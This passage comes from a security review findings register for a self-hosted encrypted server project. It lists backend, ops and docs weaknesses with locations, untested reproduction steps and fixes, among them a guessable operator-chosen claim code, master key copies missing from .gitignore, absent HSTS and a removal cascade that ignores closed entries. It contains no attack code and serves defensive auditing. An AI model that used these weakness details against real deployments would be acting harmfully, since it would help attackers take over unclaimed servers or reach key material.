- Where: FeatureManager.java :882-895 (`remove` recurses over `findEntriesAbout` with no `allowed` and no `refuseClosed` per child), :512-534 (`removeEntry` checks the entry and its ancestors), :898-910 (`prune`); FEATURES.md :141 ("an entry about another goes when that one is removed") against :76 ("A closed entry cannot be ... removed")
- Reproduction: Would be confirmed by: in `plans`, Member A (plan author) removes the plan after B added an `expense` or `payment` (both `remove: ["author"]`): 200 with B's entries in `removed`; and close a child (a kind with `close` and `about`), then remove its open parent: the closed child goes too. Not run.
- To close it: In `remove`, refuse (ILLEGAL_ACTION naming the first closed descendant) when a descendant is closed, for `removeEntry` only; write the cascade rule into the declaration contract. The cascade over the remove rule is designed (FeaturesTest.testWhoMayRemoveAndWhatGoesAlong asserts a Member's vote goes with the note); only the closed-child hole contradicts the text.

### R6-FEAT-5: The depth cap of 16 leaves orphans and weakens the closed check, and `about_id` has no foreign key

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Fix if cheap: only the orphan / foreign key remainder is new; negligible likelihood (the shipped chain is 3 deep); belongs with R5-FEAT-5 (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureManager.java :99 (MAX_DEPTH), :774 (`refuseClosed` stops at 16), :883 (`remove` stops at 16); eds-schema.sql :684 (`about_id INTEGER`, no foreign key)
- Reproduction: Would be confirmed by: a declaration with 17 or more chained kinds (32 allowed) and entries that deep, remove the first: the deepest entries stay with a dangling `about_id`. The reviewer's chain of 18 with a self kind cannot be built (a kind with `about` needs one for its first entry, R5-FEAT-5 (b)); his claim that `closeEntry` checks only the direct parent is not real (:556-559 walks the chain). Not run.
- To close it: Reject a declaration whose `about` chain is longer than 16, together with the cycle check of R5-FEAT-5.

### R6-FEAT-7: Edits, closes and removals of entries are invisible to a client which was offline: no new position, no "changed after"

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Owner decision: unread means new entries by the design of the text; a client which missed a socket event sees an edit only on a full relist (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureManager.java :462-501 (`changeEntry` keeps the position, sets only `changed`), :548-580 (`closeEntry` sets neither), :512-534 (removal); FeatureDao.java :172-232 (only `position` filters, no `changed`, no tombstone); FEATURES.md :137-138 (count / after mean "unread")
- Reproduction: Would be confirmed by: a client syncs `after=P`; meanwhile a message is edited, another removed and a plan closed; `list?after=P` and `count?after=P` show none of them. Not run.
- To close it: Give a change and a close a new position (as `replace()` does), or document "relist after a gap".

### R6-FEAT-8: The owner tag lets a database copy group entries by author; FEATURES.md says a copy shows "neither author nor who wrote what"

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Docs
- Relevance: Fix if cheap: two documents disagree (proposal of 2026-12-03; the owner may overrule)
- Where: EntrySeals.java ownerTag (deterministic per Circle Secret and Member); FeatureManager.java :436; EntryEntity.java :70; FEATURES.md :114-117 against SECURITY.md :56, :501 ("who wrote when" is seen by design, hiding it is not a goal); see R6-CRYPTO-9
- Reproduction: Would be confirmed by: add three entries as two Members in a test database (as `testTheDatabaseShowsNeitherAuthorNorContent`) and select `owner_tag` from `eds_entries`: identical tags for one Member's entries, different for the other. Not run.
- To close it: Change the FEATURES.md sentence to what SECURITY.md says (grouping by author is visible, the identity is not); no code change.

### R6-FEAT-10: A damaged entry content is answered as success with `content: null`

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: needs a corrupted row (database write access or disk damage); the sanity check already reports it). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: no hurry (proposal of 2026-12-03; the owner may overrule)
- Where: FeatureManager.java :1098-1111 (`content()` catches RuntimeException and returns null), :591-598 (the single read the same)
- Reproduction: Would be confirmed by: corrupt one entry's data bytes in a test database and `GET` it: 200 with no content (the author may then "change" it blindly). Not run.
- To close it: INTEGRITY_ERROR on the single read, a `damaged` flag in lists.

### R6-FEAT-11: Test gaps of the feature code: no test for a concurrent prune, a removed Member, a replaced declaration with entries, a chain deeper than 16, the REST rate, ageing on PostgreSQL

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: tests only; they belong to the fixes of R5-FEAT-2, R5-FEAT-3, R5-FEAT-4, R5-FEAT-5 and R5-FEAT-6). round 6 (read-only review, not run)
- Scope: Backend
- Relevance: Accept: not a defect of the code (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/src/test/java/net/haugr/eds/core/FeaturesTest.java
- Reproduction: Read the test list; none of the cases above is covered (no test was removed since bc13ac3b^). Not run.
- To close it: Add each test with the fix of its row.

### R6-BBOX-4: No supervision of the container: a crash or an OOM kill leaves the stone down until somebody notices

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: operations; the owner may raise it: for a family stone with no one watching, one flag closes it). round 6 (read-only review, not run)
- Scope: Ops
- Relevance: Accept: operations, the deployment is not decided; low to medium for an unattended stone (proposal of 2026-12-03; the owner may overrule)
- Where: accessories/podman/stone :1328 (`podman run -d`, no `--restart`, no `--health-on-failure`), :1564-1570 (unit: `Type=oneshot`, `RemainAfterExit=yes`, `Restart=on-failure` only retries the start); Containerfile HEALTHCHECK marks unhealthy, nothing acts on it
- Reproduction: Would be confirmed by: `podman kill -s KILL stone`, wait, `stone status`: nothing starts it again. Not run.
- To close it: `--restart=on-failure` on the run line (or a Quadlet unit).

### R6-BBOX-5: `masterkey.next` and `masterkey.retired` are not in the .gitignore beside `masterkey`

- Severity: Low; SUSPECTED (read-only review, not run); regression of 9d98cab1
- Status: Open. round 6 (read-only review, not run); regression of 9d98cab1
- Regression of 9d98cab1: the two files did not exist at bc13ac3b^; the commit which made them (the MasterKey replacement in the scripts, eds.sh :24-25) had to extend the ignore list and did not; `.gitignore` has not been touched since
- Scope: Ops
- Relevance: Fix if cheap: a regression of ours (the owner's rule: fix at once), one line in the .gitignore; a committed MasterKey copy would be serious, and the retired file opens old database copies (owner, 2026-12-03)
- Where: accessories/podman/.gitignore (lists `logs/`, `eds.env`, `masterkey` only); eds.sh :21-25 put `.next` and `.retired` in the same directory
- Reproduction: `eds.sh masterkey generate --next; git status` shows `accessories/podman/masterkey.next` as untracked; `git check-ignore -v` prints nothing for both names (checked by the reviewer). Not run here.
- To close it: `masterkey*` in accessories/podman/.gitignore.

### R6-BBOX-6: The stone script cannot talk to a stone which serves HTTPS itself, and reports a healthy stone as broken

- Severity: Low; SUSPECTED (read-only review, not run); regression of 703ce1c1
- Status: Open. round 6 (read-only review, not run); regression of 703ce1c1
- Regression of 703ce1c1: at bc13ac3b^ a certificate did not close the plain port (insecure-requests enabled by default), so the script worked; 703ce1c1 (OPS-1) made 308 (redirect to EDS_PUBLIC_HOST) or 426 the default with a certificate and the script (curl without -L, wget in `inContainer`) was not changed; the management probe on port 9000 is unaffected
- Scope: Ops
- Relevance: Fix if cheap: a regression of ours (the owner's rule: fix at once); the claim of a TLS stone by script fails on the no-root TLS route (owner, 2026-12-03)
- Where: accessories/podman/stone :160 (`apiUrl` always `http://`), :212 (`edsVersion`, wget), :1744 and :1784 (curl without -L), loadMasterKey, rotateMasterKey, doStatus; TransportPolicy.java :30-36
- Reproduction: Would be confirmed by: configure `stone help tls` as written (certificate, `EDS_PUBLIC_HOST`), then `stone start`, `stone status`, `stone masterkey load`: "no answer" / "[FAIL]"; the claim by the script fails. Not run.
- To close it: The script uses `https://localhost:<tls port>` with `-k` when `EDS_TLS_CERT` is set, or the plain port stays on the container loopback.

### R6-BBOX-9: The README states the promise as an absolute ("Whoever runs the server sees only ciphertext"); the qualification is only in SECURITY.md

- Severity: Low; SUSPECTED (read-only review, not run); regression of 960f410c
- Status: Open. round 6 (read-only review, not run); regression of 960f410c
- Regression of 960f410c: documentation: the sentence is new in the README rewrite (the README at bc13ac3b^ made no such claim); SECURITY.md :21, :70, :71, :490, :498 carry the qualification (a host operator who changes the stone or ends the TLS sees the plaintext), the README does not; the rule gives it to the change which wrote it
- Scope: Docs
- Relevance: Owner decision: the wording of the project's own promise (proposal of 2026-12-03; the owner may overrule)
- Where: README.md :10-11 (and :28-29, the System Administrator paragraph); SECURITY.md :21, :70, :71, :490, :498; RUNNING.md ("the usual way": proxy, stone and TLS key on one host)
- Reproduction: Read the files. Not run.
- To close it: One qualifying sentence naming the host operator who changes the stone or ends the TLS (the owner's wording).

### R6-BBOX-10: The proxy templates add no HSTS header, although RUNNING.md and SECURITY.md say the proxy adds it

- Severity: Low; SUSPECTED (read-only review, not run); regression of 703ce1c1
- Status: Accepted (small groups: operations; documentation and templates only). round 6 (read-only review, not run); regression of 703ce1c1
- Regression of 703ce1c1: documentation part only: no HSTS anywhere at bc13ac3b^ either, but 703ce1c1 added RUNNING.md :1193 and SECURITY.md :403 ("a proxy adds its own"), which make the proxy path rely on a header the templates (also touched by 6cdf603a) never set; the stone's own behaviour is independent; the owner decides whether it counts
- Scope: Ops
- Relevance: Accept: operations; a cheap fix of two templates (proposal of 2026-12-03; the owner may overrule)
- Where: accessories/podman/stone helpProxy (nginx: no `add_header`, port 80 does `return 301`; Caddy: no `header Strict-Transport-Security`); SecureTransport (HSTS only when `request.isSSL()`); RUNNING.md :1193; SECURITY.md :403
- Reproduction: Read the templates. Not run.
- To close it: Add `add_header Strict-Transport-Security "max-age=31536000" always;` to the nginx block and the `header` line to the Caddy block.

### R6-BBOX-11: The storage ceiling does not know the disk: the default of 250 GiB is above a small volume, and PostgreSQL then fails everything

- Severity: Low; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Open. round 6 (read-only review, not run)
- Scope: Ops
- Relevance: Owner decision: the default value for a group with no operations person; an accident, not an attack, but a full disk stops the logins too (00ae132a only moved the check, it did not change the default) (proposal of 2026-12-03; the owner may overrule)
- Where: SchemaManager.java :157-173 (250 GiB when `eds.data.max.total.size` is 0); StandardSetting.STREAM_MAX_OBJECT_SIZE (1000 MiB); no per-Member quota; RUNNING.md :299, :330
- Reproduction: Would be confirmed by: a PostgreSQL volume smaller than 250 GiB, fill it with uploads of 1000 MiB. Not run.
- To close it: Ask for the volume size at `stone init`, or say in `help postgresql` that the ceiling must be set.

### R6-BBOX-14: An operator-chosen claim code is only length-checked, and claims are guessed at passphrase speed on an unclaimed stone

- Severity: Info; SUSPECTED (read-only review, not run); regression of 04298471
- Status: Open. round 6 (read-only review, not run); regression of 04298471
- Regression of 04298471 (also 19ebef5f, 1d088f34): the claim code does not exist at bc13ac3b^ (anyone could claim a fresh stone, ACCESS-4), so the net effect is far better; the weak check (`ClaimCode.validate`: MIN_LENGTH 16, no entropy test) and the unclaimed refusal path (`refused()`: only the passphrase cost, no per-name delay, MasterKeyManager :887-889; the delay is in the claimed branch :893) are new with 04298471; the owner decides whether it counts
- Scope: Backend
- Relevance: Fix if cheap: guessable only for a human-chosen code on a public unclaimed stone (proposal of 2026-12-03; the owner may overrule)
- Where: ClaimCode.java :63, :159 (MIN_LENGTH 16); MasterKeyManager.java :887-889 (`refused`), :893
- Reproduction: Would be confirmed by: `EDS_CLAIM_CODE=aaaaaaaaaaaaaaaa` on a public unclaimed stone, then guess. Not run. The default code is random (128 bit).
- To close it: Run a configured code through the EntropyVerifier, or say "random only" in the help.

### R6-BBOX-17: `stone start` removes any stopped container with the container name

- Severity: Info; SUSPECTED (read-only review, not run); long-standing (the regression check found no change of ours as the cause)
- Status: Accepted (small groups: operations; the name is the stone's own (`STONE_NAME`)). round 6 (read-only review, not run)
- Scope: Ops
- Relevance: Accept: operations (proposal of 2026-12-03; the owner may overrule)
- Where: accessories/podman/stone :1318 (`podman rm "${name}"`, no label check)
- Reproduction: Read the script. Not run.
- To close it: Remove only a container with the EDS label.
